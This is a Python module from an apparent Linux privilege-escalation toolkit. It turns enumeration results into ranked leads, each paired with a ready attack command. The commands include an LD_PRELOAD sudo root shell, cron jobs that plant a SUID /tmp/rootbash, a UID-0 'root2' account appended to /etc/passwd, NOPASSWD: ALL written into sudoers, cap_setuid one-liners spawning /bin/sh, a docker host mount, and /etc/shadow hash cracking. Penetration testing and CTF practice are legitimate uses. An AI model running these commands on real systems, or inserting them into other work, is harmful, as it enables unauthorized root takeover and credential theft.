"""Turn collected facts into findings and a ranked "Where to start" list.

Every weight lives in SCORES, the same idea as recon/leads.py: modules report a
lead *kind* and this table decides how promising it is, so the ranking is
deterministic and easy to argue about in a pull request. We reuse recon's
`Lead`, `Finding` and `leads.rank`; only the score table is privesc's own.
"""

from __future__ import annotations

import re
from dataclasses import dataclass, field

from soul_toolkit.core.models import Finding, Lead
from soul_toolkit.privesc import gtfobins
from soul_toolkit.privesc.parse import Facts
from soul_toolkit.recon import leads as leads_mod

# Higher = try it sooner. Roughly: a direct root shell > write a file root reads/runs
# > a known-good local technique > credentials to reuse > version checks to confirm.
SCORES: dict[str, int] = {
    "sudo-all": 100,            # sudo ALL, or NOPASSWD: ALL
    "writable-passwd": 98,      # /etc/passwd writable -> add a root user
    "sudo-gtfo": 96,            # sudo a binary with a known shell escape
    "sudo-preload": 95,         # sudo keeps LD_PRELOAD / LD_LIBRARY_PATH
    "writable-sudoers": 95,     # /etc/sudoers(.d) writable
    "cron-writable": 94,        # a script a root cron job runs is writable by us
    "cron-wildcard": 93,        # root's cron runs tar & co. on `*` in a folder we can write to
    "docker-group": 93,         # docker group = root via a container mount
    "writable-unit": 92,        # a systemd unit file is writable
    "lxd-group": 91,            # lxd/lxc group = root via a privileged container
    "caps-setuid": 90,          # cap_setuid/setgid on a shell-capable binary
    "sudo-file": 89,            # sudo a binary that reads or writes any file
    "suid-gtfo": 88,            # SUID binary with a known shell escape
    "suid-file": 87,            # SUID binary that reads or writes any file as root
    "shadow-readable": 86,      # /etc/shadow readable -> crack hashes offline
    "nfs-norootsquash": 82,     # exported share with no_root_squash
    "pwnkit": 78,               # pkexec present (CVE-2021-4034) - confirm the version
    "mysql-root": 77,           # the MySQL server runs as root
    "suid-known-bad": 77,       # SUID program whose version has a published root exploit
    "sudo-baron-samedit": 76,   # sudo in the CVE-2021-3156 range - confirm the version
    "disk-group": 72,           # disk group = raw read of the filesystem
    "sudo-user": 74,            # sudo as another, non-root user
    "suid-owner": 71,           # SUID, but owned by another non-root user
    "sudo-other": 70,           # a sudo entry we can't map to a known escape
    "sudo-password": 64,        # sudo -l wants our password, so we couldn't look
    "ssh-key": 60,              # a readable private key to reuse
    "sgid-gtfo": 42,            # SGID binary with a shell escape (group, not root)
    "shadow-group": 56,         # shadow group = read the hashes
    "writable-ldso": 55,        # ld.so.conf(.d) writable -> library hijack
    "creds-config": 52,         # config files we can read that mention a password
    "suid-limited": 50,         # SUID binary whose trick only works on some versions
    "suid-unknown": 48,         # a non-standard SUID binary worth a look
    "history": 44,              # shell history that may hold passwords
    "adm-group": 40,            # adm group = read the logs
    "kernel-dirtypipe": 38,     # kernel in the Dirty Pipe range - confirm, then exploit
    "kernel-dirtycow": 35,      # old kernel: Dirty COW
}


def score_for(kind: str) -> int:
    try:
        return SCORES[kind]
    except KeyError:  # pragma: no cover - guards against a typo in a new check
        raise ValueError(f"unknown privesc lead kind {kind!r}; add it to SCORES") from None


@dataclass
class PrivescResult:
    facts: Facts
    findings: list[Finding] = field(default_factory=list)
    leads: list[Lead] = field(default_factory=list)
    checked_clean: list[str] = field(default_factory=list)  # checks that found nothing
    not_checked: list[str] = field(default_factory=list)    # checks the target didn't let us do
    evidence: dict[int, list[Finding]] = field(default_factory=dict)  # id(lead) -> what it rests on

    def because(self, lead: Lead) -> list[Finding]:
        return self.evidence.get(id(lead), [])


class _Collector:
    def __init__(self, target: str = "TARGET_IP") -> None:
        self.target = target  # for commands run from the attacking machine
        self.skipped: list[str] = []
        self.findings: list[Finding] = []
        self.leads: list[Lead] = []
        self.evidence: dict[int, list[Finding]] = {}

    def finding(self, module: str, title: str, severity: str = "info", detail: str = "",
                data=None) -> Finding:
        self.findings.append(Finding(module, 0, title, severity, detail, data or {}))
        return self.findings[-1]

    def lead(self, kind: str, title: str, why: str, command: str = "", because: list[Finding] | None = None) -> None:
        """*because* is what the lead rests on; by default the finding reported just before it."""
        lead = Lead(kind, 0, title, why, command, score_for(kind))
        self.leads.append(lead)
        self.evidence[id(lead)] = self.findings[-1:] if because is None else because


# --------------------------------------------------------------------------- sudo

_SUDO_ENTRY = re.compile(r"^\s*\(([^)]*)\)\s+(.*)$")
_SUDO_TAG = re.compile(r"\b(?:NOPASSWD|PASSWD|SETENV|NOSETENV|NOEXEC|EXEC|LOG_INPUT|LOG_OUTPUT):")


@dataclass
class SudoRule:
    runas: str      # "root", or the other user the command runs as
    binary: str     # absolute path, or "ALL"
    args: str       # fixed arguments ("" = you choose them)
    nopasswd: bool


def sudo_rules(lines: list[str]) -> list[SudoRule]:
    out: list[SudoRule] = []
    for line in lines:
        m = _SUDO_ENTRY.match(line)
        if not m:
            continue
        users = [u.strip() for u in m.group(1).split(":")[0].split(",")]
        runas = "root" if {"root", "ALL"} & set(users) else users[0]
        if "!root" in users:
            runas = "ALL,!root"
        nopasswd = "NOPASSWD:" in m.group(2)
        for command in _SUDO_TAG.sub(" ", m.group(2)).split(","):
            binary, _, args = command.strip().partition(" ")
            if binary == "ALL" or binary.startswith("/"):
                out.append(SudoRule(runas, binary, "" if args.strip() == "*" else args.strip(), nopasswd))
    return out


def _check_sudo(f: Facts, c: _Collector) -> None:
    lines = f.lines("sudo")
    if "##password-required" in lines:
        c.skipped.append("sudo rights: `sudo -l` needs this user's password. Run it yourself if you know it.")
        c.lead("sudo-password", "Run sudo -l yourself",
               "sudo asked for a password, so its rules aren't in this report. If you know this user's "
               "password, this is the first thing to look at.", "sudo -l")
        return

    kept = next((v for v in ("LD_PRELOAD", "LD_LIBRARY_PATH")
                 for ln in lines if "env_keep" in ln and v in ln), "")
    rules = sudo_rules(lines)
    if kept and any(r.runas == "root" for r in rules):
        c.finding("sudo", f"sudo keeps {kept}", "high",
                  f"sudo passes {kept} through, so any command you may run as root can be made to load "
                  "your own shared library.")
        program = next(r for r in rules if r.runas == "root")
        run = "find" if program.binary == "ALL" else f"{program.binary} {program.args}".strip()
        if kept == "LD_PRELOAD":
            why = ("sudo lets you choose a library that loads before the program does, as root. Write a small C "
                   "file, x.c, whose _init() function clears LD_PRELOAD and starts a shell. Then build it and "
                   "load it into any command you may run.")
            command = (f"gcc -fPIC -shared -nostartfiles -o /tmp/x.so /tmp/x.c && sudo LD_PRELOAD=/tmp/x.so {run}")
        else:
            why = ("sudo lets you choose the folder a program's libraries come from, as root. Pick a library from "
                   "this list, build your own with the same name in /tmp, then run the command with "
                   "LD_LIBRARY_PATH=/tmp.")
            command = f"ldd {run.split()[0]}"
        c.lead("sudo-preload", f"sudo keeps {kept} -> root shell", why, command)

    seen: set[tuple[str, str, bool]] = set()
    unrestricted: Unrestricted = {}
    for r in rules:
        rule = (r.runas, r.binary, bool(r.args))   # the same program can be listed with and without arguments
        if rule in seen:
            continue
        seen.add(rule)
        base = gtfobins.basename(r.binary)
        tag = ", no password" if r.nopasswd else ""
        full = f"{r.binary} {r.args}".strip()

        if r.runas == "ALL,!root":
            c.finding("sudo", f"sudo: {base} as anyone except root", "medium",
                      "sudo before 1.8.28 has a bug (CVE-2019-14287) where user ID -1 gets past `!root`.")
            c.lead("sudo-user", f"sudo {base} as anyone but root",
                   "Try CVE-2019-14287 if sudo is older than 1.8.28; otherwise run it as another user.",
                   f"sudo -u#-1 {'/bin/bash' if r.binary == 'ALL' else full}")
        elif r.runas != "root":
            c.finding("sudo", f"sudo: {base} as {r.runas}{tag}", "medium",
                      f"You can run `{full}` as `{r.runas}`. That isn't root, but {r.runas} may have more rights.")
            c.lead("sudo-user", f"Become {r.runas} with sudo {base}",
                   f"This runs as {r.runas}, not root. Move to that user, then run privesc again.",
                   f"sudo -u {r.runas} {'/bin/bash' if r.binary == 'ALL' else full}")
        elif r.binary == "ALL":
            c.finding("sudo", f"sudo: any command as root{tag}", "high", "This user may run anything as root.")
            c.lead("sudo-all", "sudo gives you a root shell", "This user can run anything as root.", "sudo -i")
        else:
            _sudo_binary(c, r, base, tag, full, unrestricted)
    _sudo_leads(c, unrestricted)


MANY_SUDO = 3
_EFFECT = {"shell": "root shell", "write": "change root's files", "read": "read root's files"}


# effect -> binaries you may run as root with any arguments, each with its finding
Unrestricted = dict[str, list[tuple[str, Finding]]]


def _sudo_leads(c: _Collector, unrestricted: Unrestricted) -> None:
    """One route per binary, or a single route when there are many that all end the same way."""
    for effect, items in unrestricted.items():
        paths = [path for path, _ in items]
        kind, what = ("sudo-gtfo" if effect == "shell" else "sudo-file"), _EFFECT[effect]
        names = [gtfobins.basename(p) for p in paths]
        if len(paths) > MANY_SUDO:
            best = gtfobins.easiest(paths)
            c.lead(kind, f"sudo {gtfobins.basename(best)}, or {len(paths) - 1} others -> {what}",
                   f"Any one of these works, as root with any arguments: {', '.join(names)}. The Sudo section "
                   "of that page has the command.", gtfobins.lookup(best).url, [x for _, x in items])
            continue
        for (path, finding), name in zip(items, names):
            c.lead(kind, f"sudo {name} -> {what}",
                   f"You can run {path} as root, with any arguments. The Sudo section of that page has "
                   "the command.", gtfobins.lookup(path).url, [finding])


def _sudo_binary(c: _Collector, r: SudoRule, base: str, tag: str, full: str,
                 unrestricted: Unrestricted) -> None:
    gt = gtfobins.lookup(r.binary)
    if gt and gt.sudo and not r.args:
        what = _EFFECT[gt.sudo]
        found = c.finding("sudo", f"sudo: {base} as root{tag}", "high",
                          f"You can run `{r.binary}` as root with any arguments: {what}.", {"url": gt.url})
        unrestricted.setdefault(gt.sudo, []).append((r.binary, found))
        return
    fixed = " The arguments are fixed, so the usual tricks don't apply directly." if r.args else ""
    c.finding("sudo", f"sudo: {base} as root{tag}", "medium",
              f"You can run `{full}` as root.{fixed} Check what it reads, writes or runs, and whether you "
              "control any of that.")
    c.lead("sudo-other", f"sudo {base} as root - look for a way in",
           f"You can run it as root.{fixed} See whether it uses a file you can change.",
           f"ls -l {r.binary}")


# --------------------------------------------------------------------------- suid / sgid

_EXIM = re.compile(r"exim4?-(\d+)\.(\d+)(?:[.-](\d+))?$")   # e.g. exim-4.84-3


def _check_suid(f: Facts, c: _Collector) -> None:
    unusual: list[str] = []
    for path in f.lines("suid"):
        base = gtfobins.basename(path)
        if base == "pkexec":
            version = _ver_tuple(f.meta.get("pkexec_version", "") + ".0")
            if version[:1] and version[0] >= 121:   # polkit 121 and later have the fix
                continue
            c.finding("suid", "pkexec is SUID (PwnKit)", "medium",
                      "pkexec is present and SUID. Unpatched polkit is vulnerable to CVE-2021-4034 "
                      "(PwnKit), a reliable local root. Confirm the polkit version before relying on it.",
                      {"url": "https://github.com/ly4k/PwnKit"})
            c.lead("pwnkit", "PwnKit (CVE-2021-4034) via pkexec",
                   "pkexec is SUID; unpatched polkit gives instant root. Check the version first.",
                   "pkexec --version")
            continue
        if base in gtfobins.COMMON_SUID:
            continue
        exim = _EXIM.match(base)
        if exim and tuple(int(x or 0) for x in exim.groups()) < (4, 86, 2):
            version = base.partition("-")[2]
            c.finding("suid", f"SUID exim {version} (CVE-2016-1531)", "medium",
                      f"`{path}` is SUID. Exim before 4.86.2 gives any local user root if it was built with Perl "
                      "support.")
            c.lead("suid-known-bad", f"exim {version} has a known root exploit",
                   f"{path} is SUID and older than 4.86.2, so it may be open to CVE-2016-1531. It only works if "
                   "exim was built with Perl support.", "searchsploit CVE-2016-1531")
            continue
        gt = gtfobins.lookup(path)
        if gt and gt.suid == "limited":
            c.finding("suid", f"SUID: {base}", "medium",
                      f"`{path}` is SUID. The known trick only works on some versions.", {"url": gt.url})
            c.lead("suid-limited", f"SUID {base} - may give a root shell",
                   f"{path} is SUID, but the trick only works on some versions.", gt.url)
        elif gt and gt.suid:
            what = _EFFECT[gt.suid]
            c.finding("suid", f"SUID: {base}", "high", f"`{path}` is SUID: {what}.", {"url": gt.url})
            c.lead("suid-gtfo" if gt.suid == "shell" else "suid-file", f"SUID {base} -> {what}",
                   f"{path} runs as its owner, normally root. The SUID section of that page has the command.", gt.url)
        else:
            unusual.append(path)
    if unusual:
        c.finding("suid", "Unusual SUID binaries", "low",
                  "These SUID-root files aren't standard. A custom or old one may be the intended "
                  "route - check versions and what each one does.",
                  {"lines": unusual})
        for path in unusual[:5]:
            c.lead("suid-unknown", f"Look at SUID {gtfobins.basename(path)}",
                   f"{path} is SUID-root and not a standard binary; check its version and behaviour.",
                   f"ls -la {path}")


    for line in f.lines("suid_other"):
        owner, _, path = line.partition(" ")
        if not path or gtfobins.basename(path) in gtfobins.COMMON_SUID:
            continue
        c.finding("suid", f"SUID file owned by {owner}: {gtfobins.basename(path)}", "medium",
                  f"`{path}` runs as `{owner}`, whoever starts it. That isn't root, but {owner} may have more rights.")
        c.lead("suid-owner", f"SUID {gtfobins.basename(path)} runs as {owner}",
               f"{path} may let you act as {owner}. Move to that user, then run privesc again.", f"ls -l {path}")


def _check_sgid(f: Facts, c: _Collector) -> None:
    for path in f.lines("sgid"):
        base = gtfobins.basename(path)
        if base in gtfobins.COMMON_SUID:
            continue
        gt = gtfobins.lookup(path)
        if gt and gt.suid == "shell":
            c.finding("sgid", f"SGID: {base}", "low",
                      f"`{path}` is SGID and has a shell escape - this gets you the file's *group*, "
                      "not root, but a privileged group (shadow, disk) can still matter.",
                      {"url": gt.url})
            c.lead("sgid-gtfo", f"SGID {base} -> group shell",
                   f"{path} runs as its group; useful if that group is privileged. See {gt.url}",
                   f"ls -l {path}")


# --------------------------------------------------------------------------- capabilities

_CAP_SHELL = ("cap_setuid", "cap_setgid")
_CAP_READ = ("cap_dac_override", "cap_dac_read_search")


def _check_caps(f: Facts, c: _Collector) -> None:
    if "##no-getcap" in f.lines("caps"):
        c.skipped.append("capabilities: getcap isn't installed on the target.")
        return
    for line in f.lines("caps"):
        path = line.split()[0] if line.split() else ""
        low = line.lower()
        base = gtfobins.basename(path)
        if base in gtfobins.COMMON_CAPS:
            continue
        if any(cap in low for cap in _CAP_SHELL):
            cap = _named_cap(low, _CAP_SHELL)
            hint = _cap_hint(base, path) if cap == "cap_setuid" else ""
            if hint:
                c.finding("caps", f"Capability: {base} has {cap}", "high",
                          f"`{line.strip()}` - this program can set its user ID to 0, which is a direct root shell.")
                c.lead("caps-setuid", f"{base} has {cap} -> root",
                       f"{path} can set its user ID to 0 through a file capability.", hint)
            else:
                c.finding("caps", f"Capability: {base} has {cap}", "medium",
                          f"`{line.strip()}` - this program can change its user or group ID. It only helps if you "
                          "can make it run something of yours.")
                c.lead("suid-unknown", f"Look at {base}, which has {cap}",
                       f"{path} can change its user or group ID. See whether you can make it run something.",
                       f"getcap {path}")
        elif any(cap in low for cap in _CAP_READ):
            c.finding("caps", f"Capability: {base} has {_named_cap(low, _CAP_READ)}", "medium",
                      f"`{line.strip()}` - this bypasses file read (or read/write) permissions, so "
                      "you can read /etc/shadow or other protected files.")
            if gtfobins.lookup(path):
                c.lead("suid-file", f"{base} -> read root's files", f"{path} has {_named_cap(low, _CAP_READ)}, so it "
                       "ignores file permissions. Use it to read /etc/shadow.", f"getcap {path}")


def _named_cap(low: str, caps: tuple[str, ...]) -> str:
    return next((cap for cap in caps if cap in low), "a capability")


def _cap_hint(base: str, path: str) -> str:
    """The one-liner that turns cap_setuid on an interpreter into a root shell, or "" if there isn't one."""
    known = gtfobins.lookup(path)
    name = known.name if known else base
    if name == "python":
        return f"{path} -c 'import os; os.setuid(0); os.system(\"/bin/sh\")'"
    if name == "vim":
        shell = 'os.execl("/bin/sh", "sh", "-c", "reset; exec sh")'
        return f"{path} -c ':py3 import os; os.setuid(0); {shell}'"
    if name == "perl":
        return f"{path} -e 'use POSIX; POSIX::setuid(0); exec \"/bin/sh\";'"
    if name in ("ruby", "php", "node", "gdb"):
        return known.url
    return ""


# --------------------------------------------------------------------------- cron

def _check_cron(f: Facts, c: _Collector) -> None:
    payload = "cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash"
    for p in f.marked("cron_scripts") + [x for x in f.marked("cron_files") if "/cron.d/" not in x.path]:
        if p.writable:
            c.finding("cron", f"Writable cron script: {p.path}", "high",
                      f"Root runs `{p.path}` from cron and you can edit it.")
            c.lead("cron-writable", f"Edit {p.path} (root runs it from cron)",
                   "Anything added to it runs as root. If it's a shell script, wait for the next run, then "
                   "/tmp/rootbash -p", f"echo '{payload}' >> {p.path}")
        elif p.mark == "N":
            c.finding("cron", f"Missing cron script you can create: {p.path}", "high",
                      f"Root's cron job runs `{p.path}`. It isn't there, and you can write to that folder.")
            c.lead("cron-writable", f"Create {p.path} (root's cron looks for it)",
                   "The script a root cron job runs doesn't exist, and you can create it. Wait for the next "
                   "run, then /tmp/rootbash -p",
                   f"printf '#!/bin/bash\\n{payload}\\n' > {p.path}; chmod +x {p.path}")
    for line in f.lines("cron_wildcards"):
        mark, _, rest = line.partition(" ")
        folder, _, rest = rest.partition("|")
        where, _, job = rest.partition("|")
        found = re.search(r"\b(tar|rsync|chown|chmod|7za?|zip)\s", job)
        tool = found.group(1) if found else ""
        if not tool:
            continue
        severity = "high" if mark == "W" else "info"
        c.finding("cron", f"Root's cron runs {tool} on *", severity,
                  f"`{where}` runs `{job}` in `{folder}`. "
                  + ("You can write to that folder, so a file name there can become an option."
                     if mark == "W" else "You can't write to that folder, so this isn't a route as things stand."),
                  {"url": f"https://gtfobins.github.io/gtfobins/{tool}/"} if tool in ("tar", "rsync") else None)
        if mark == "W":
            c.lead("cron-wildcard", f"Root's cron runs {tool} * in {folder}",
                   f"{where} runs `{job}` there as root. The shell turns * into file names, so a file whose name "
                   f"looks like an option is read as one by {tool}. "
                   + (f"Look up the {tool} option that runs a command, and create files with those names in {folder}."
                      if tool in ("tar", "rsync") else f"Look at which {tool} options would help you."),
                   f"https://gtfobins.github.io/gtfobins/{tool}/" if tool in ("tar", "rsync") else f"cat {where}")
    tables = [p for p in f.marked("cron_files") if "/cron.d/" in p.path]
    tables += [p for p in f.marked("critical") if p.path == "/etc/crontab"]
    for p in tables:
        if p.writable:
            c.finding("cron", f"Writable cron table: {p.path}", "high", f"You can add your own root job to `{p.path}`.")
            c.lead("cron-writable", f"Add a root job to {p.path}",
                   "Cron runs every line in this file as the user you name. Wait a minute, then /tmp/rootbash -p",
                   f"echo '* * * * * root {payload}' >> {p.path}")
    # Surface the crontab so the report shows what runs, even when nothing is writable.
    crontab = f.lines("cron_crontab")
    if crontab:
        c.finding("cron", "System crontab", "info",
                  "Scheduled jobs. Look for scripts in writable paths, wildcards (tar/rsync "
                  "injection), or a PATH set to somewhere you can write.", {"lines": crontab})


# --------------------------------------------------------------------------- critical files

def _check_critical(f: Facts, c: _Collector) -> None:
    for p in f.marked("critical"):
        name = p.path
        if name == "/etc/passwd" and p.writable:
            c.finding("files", "/etc/passwd is writable", "high",
                      "You can add a root-UID account with a known password.")
            c.lead("writable-passwd", "Add a root user to /etc/passwd",
                   "/etc/passwd is writable, so you can append a UID-0 account you control.",
                   "echo \"root2:$(openssl passwd -1 toor):0:0:root:/root:/bin/bash\" "
                   ">> /etc/passwd; su root2  # password: toor")
        elif name == "/etc/shadow" and p.readable:
            c.finding("files", "/etc/shadow is readable", "high",
                      "You can read the password hashes and crack them offline with john/hashcat.")
            c.lead("shadow-readable", "Crack hashes from /etc/shadow",
                   "/etc/shadow is readable, so you can take the hashes and guess the passwords on your own machine. "
                   "Save root's hash to hash.txt there, then: john --wordlist=rockyou.txt hash.txt",
                   "grep '^root:' /etc/shadow | cut -d: -f2")
        elif name in ("/etc/sudoers",) and p.writable:
            c.finding("files", "/etc/sudoers is writable", "high",
                      "Grant yourself NOPASSWD: ALL.")
            c.lead("writable-sudoers", "Give yourself sudo in /etc/sudoers",
                   "/etc/sudoers is writable.",
                   f"echo '{f.user} ALL=(ALL) NOPASSWD: ALL' >> /etc/sudoers")
        elif name == "/etc/sudoers.d" and p.writable:
            c.finding("files", "/etc/sudoers.d is writable", "high",
                      "Drop a sudoers file granting yourself NOPASSWD: ALL.")
            c.lead("writable-sudoers", "Drop a file in /etc/sudoers.d",
                   "/etc/sudoers.d is writable.",
                   f"echo '{f.user} ALL=(ALL) NOPASSWD: ALL' > /etc/sudoers.d/x")
        elif name in ("/etc/ld.so.conf", "/etc/ld.so.conf.d") and p.writable:
            c.finding("files", f"{name} is writable", "medium",
                      "You can add a library search path and hijack a library a privileged binary loads.")
            c.lead("writable-ldso", f"Library hijack via {name}",
                   f"{name} is writable; point the loader at a directory you control.")


def _check_units(f: Facts, c: _Collector) -> None:
    for path in f.lines("writable_units"):
        c.finding("systemd", f"Writable unit: {path}", "high",
                  f"`{path}` is a systemd unit you can edit. Set ExecStart to your payload; it runs "
                  "as the unit's User (often root) on start or on its timer.")
        c.lead("writable-unit", f"Hijack {gtfobins.basename(path)}",
               "A systemd unit file is writable; what you put in ExecStart runs as its User.",
               f"# edit ExecStart= in {path}, then: systemctl daemon-reload && systemctl start ...")


def _check_exports(f: Facts, c: _Collector) -> None:
    for line in f.lines("exports"):
        if line.strip().startswith("#"):
            continue
        if "no_root_squash" in line:
            share = line.split()[0] if line.split() else "the share"
            c.finding("nfs", "NFS export with no_root_squash", "high",
                      f"`{line.strip()}` - mount it from a box where you're root, drop a SUID binary "
                      "in it, and run that SUID binary here.")
            c.lead("nfs-norootsquash", f"Mount {share} and plant a SUID binary",
                   "no_root_squash means root on your machine is root on the share. Mount it, copy a program that "
                   "starts a shell into it, make it SUID as root, then run that file on the target.",
                   f"sudo mkdir -p /tmp/nfs && sudo mount -o rw,nolock {c.target}:{share} /tmp/nfs")


# --------------------------------------------------------------------------- groups

_GROUP_CHECKS = {
    "docker": ("docker-group", "high",
               "Members of the docker group can mount the host filesystem as root inside a container.",
               "docker images  # pick one it already has, then: docker run -v /:/mnt --rm -it IMAGE chroot /mnt sh"),
    "lxd": ("lxd-group", "high",
            "The lxd/lxc group can launch a privileged container that mounts the host as root.",
            "# lxd init; import an alpine image; launch with security.privileged, mount / "),
    "lxc": ("lxd-group", "high", "The lxc group can launch a privileged container.",
            "# see the lxd privesc technique"),
    "disk": ("disk-group", "medium",
             "The disk group can read the raw filesystem device, so you can read any file (debugfs).",
             "debugfs /dev/sda1  # then cat /etc/shadow"),
    "shadow": ("shadow-group", "medium",
               "The shadow group can read /etc/shadow and crack the hashes.",
               "cat /etc/shadow"),
    "adm": ("adm-group", "low",
            "The adm group can read system logs, which sometimes hold credentials.",
            "grep -ri pass /var/log 2>/dev/null"),
}


def _check_groups(f: Facts, c: _Collector) -> None:
    groups = set(f.groups)
    for group, (kind, sev, why, cmd) in _GROUP_CHECKS.items():
        if group in groups:
            c.finding("groups", f"Member of the {group!r} group", sev, why, {})
            c.lead(kind, f"Abuse the {group} group", why, cmd)


# --------------------------------------------------------------------------- creds

_LIKELY = re.compile(
    r"auth|login|cred|passw|secret|\.env$|config\.(php|inc|ini|ya?ml|json)|settings|database|db\.", re.I)


def _config_rank(path: str) -> tuple[int, str]:
    """Files named after a login first, package defaults that only mention passwords in comments last."""
    if path.startswith("/etc/mysql/") or "/node_modules/" in path or "/vendor/" in path:
        return (2, path)
    return (0 if _LIKELY.search(gtfobins.basename(path)) else 1, path)


def _check_creds(f: Facts, c: _Collector) -> None:
    keys = [p.path for p in f.marked("ssh_keys") if p.readable]
    if keys:
        c.finding("creds", "Readable SSH private keys", "medium",
                  "Private keys you can read. Try each against this host and others as its owner.",
                  {"lines": keys})
        c.lead("ssh-key", "Reuse a readable SSH private key",
               "A private key readable by you may log in as its owner here or elsewhere.",
               f"ls -l {keys[0]}; cat {keys[0]}")
    configs = sorted(f.lines("configs"), key=_config_rank)[:25]
    if configs:
        c.finding("creds", "Config files mentioning a password", "medium",
                  "Readable files that mention a password, most likely ones first. People reuse passwords, so "
                  "try what you find with `su`, for root too.",
                  {"lines": configs})
        c.lead("creds-config", "Read configs for a reusable password",
               f"{len(configs)} file{'s' if len(configs) != 1 else ''} you can read may hold a password, and people "
               "reuse them. Start with "
               f"{configs[0]}, then try what you find with su, for root too.", f"cat {configs[0]}")
    history = [p.path for p in f.marked("history") if p.readable]
    if history:
        c.finding("creds", "Readable shell history", "low",
                  "History files can hold passwords typed on the command line.", {"lines": history})
        c.lead("history", "Grep shell history for secrets",
               "Readable history may hold a password typed on the command line, such as mysql -uroot -p<password>.",
               f"cat {' '.join(history[:3])}")


# --------------------------------------------------------------------------- system / versions

_VER = re.compile(r"(\d+)\.(\d+)(?:\.(\d+))?(?:p(\d+))?")


def _ver_tuple(text: str) -> tuple[int, ...]:
    m = _VER.search(text)
    if not m:
        return ()
    return tuple(int(g) for g in m.groups(default="0"))


# Stable releases that got the fix, by kernel series.
_DIRTY_PIPE_FIXED = {(5, 10): 102, (5, 15): 25, (5, 16): 11}
_DIRTY_COW_FIXED = {(4, 4): 26, (4, 7): 9}


def _check_services(f: Facts, c: _Collector) -> None:
    procs = f.lines("procs")
    for line in procs:
        parts = line.split(None, 2)
        command = parts[2] if len(parts) > 2 else ""
        if gtfobins.basename(command.split(" ")[0]) in ("mysqld", "mariadbd"):
            c.finding("services", "MySQL runs as root", "medium",
                      "The database server runs as root instead of its own account, so whatever it can be made to "
                      "run or write happens as root.", {"lines": [line]})
            c.lead("mysql-root", "MySQL runs as root",
                   "If you can log in as MySQL's root user, a user-defined function (UDF) can run commands as root. "
                   "First see whether it lets you in without a password.", "mysql -u root -e 'select user()'")
            break
    if procs:
        c.finding("services", f"{len(procs)} processes running as root", "info",
                  "One snapshot. Something custom here may be a scheduled job you can't see directly; pspy shows "
                  "jobs as they start.", {"lines": procs[:80]})


def _check_system(f: Facts, c: _Collector) -> None:
    sudo_v = f.meta.get("sudo_version", "")
    v = _ver_tuple(sudo_v)
    # CVE-2021-3156 (Baron Samedit): 1.8.2 to 1.8.31p2, and 1.9.0 to 1.9.5p1.
    baron = (1, 8, 2) <= v[:3] <= (1, 8, 31) or (1, 9, 0) <= v[:3] < (1, 9, 5) or (v[:3] == (1, 9, 5) and v[3] < 2)
    if baron:
        c.finding("system", "sudo may be vulnerable to Baron Samedit (CVE-2021-3156)", "medium",
                  f"Reported sudo version: {sudo_v}. Versions 1.8.2-1.8.31p2 and 1.9.0-1.9.5p1 have a heap "
                  "overflow that gives root. Many distros backported a fix, so confirm before relying on it.",
                  {"url": "https://github.com/blasty/CVE-2021-3156"})
        c.lead("sudo-baron-samedit", "Check sudo for Baron Samedit (CVE-2021-3156)",
               "The sudo version is in the vulnerable range; confirm with the check, then exploit.",
               "sudoedit -s /  # error starting 'sudoedit:' = vulnerable, 'usage:' = patched")

    kernel = f.kernel
    kv = _ver_tuple(kernel)
    if (5, 8) <= kv[:2] <= (5, 16) and kv[2] < _DIRTY_PIPE_FIXED.get(kv[:2], 999):
        c.finding("system", "Kernel in the Dirty Pipe range (CVE-2022-0847)", "low",
                  f"Kernel {kernel}. 5.8 through 5.16.11 are affected by Dirty Pipe. Confirm the exact "
                  "patch level - distros fixed it in point releases.", {})
        c.lead("kernel-dirtypipe", "Check the kernel for Dirty Pipe (CVE-2022-0847)",
               f"Kernel {kernel} is in the Dirty Pipe range; confirm the exact build before exploiting.",
               "uname -r")
    elif kv and kv[:3] < (4, 8, 3) and kv[2] < _DIRTY_COW_FIXED.get(kv[:2], 999):
        c.finding("system", "Old kernel - possibly Dirty COW (CVE-2016-5195)", "low",
                  f"Kernel {kernel} predates the Dirty COW fix.", {})
        c.lead("kernel-dirtycow", "Check the kernel for Dirty COW (CVE-2016-5195)",
               f"Kernel {kernel} predates the fix.", "uname -r")


# --------------------------------------------------------------------------- driver

_CHECKS = [
    ("sudo rights", _check_sudo),
    ("SUID binaries", _check_suid),
    ("SGID binaries", _check_sgid),
    ("capabilities", _check_caps),
    ("cron jobs", _check_cron),
    ("critical file permissions", _check_critical),
    ("writable systemd units", _check_units),
    ("NFS exports", _check_exports),
    ("group memberships", _check_groups),
    ("credentials and keys", _check_creds),
    ("services running as root", _check_services),
    ("kernel and sudo versions", _check_system),
]

CHECK_NAMES = tuple(label for label, _ in _CHECKS)


def runs_on(lead: Lead) -> str:
    """Where a lead's command belongs: "target", "you" (the attacking machine) or "read" (a link)."""
    if lead.command.startswith("https://"):
        return "read"
    return "you" if lead.kind in ("nfs-norootsquash", "suid-known-bad") else "target"


def analyze(facts: Facts, target: str = "TARGET_IP") -> PrivescResult:
    result = PrivescResult(facts=facts)
    if facts.is_root:  # root can write everything, so every check would "find" something
        return result
    for label, check in _CHECKS:
        c = _Collector(target)
        check(facts, c)
        result.not_checked.extend(c.skipped)
        if not c.findings and not c.leads and not c.skipped:
            result.checked_clean.append(label)
        result.findings.extend(c.findings)
        result.leads.extend(c.leads)
        result.evidence.update(c.evidence)
    result.leads = leads_mod.rank(result.leads)
    return result
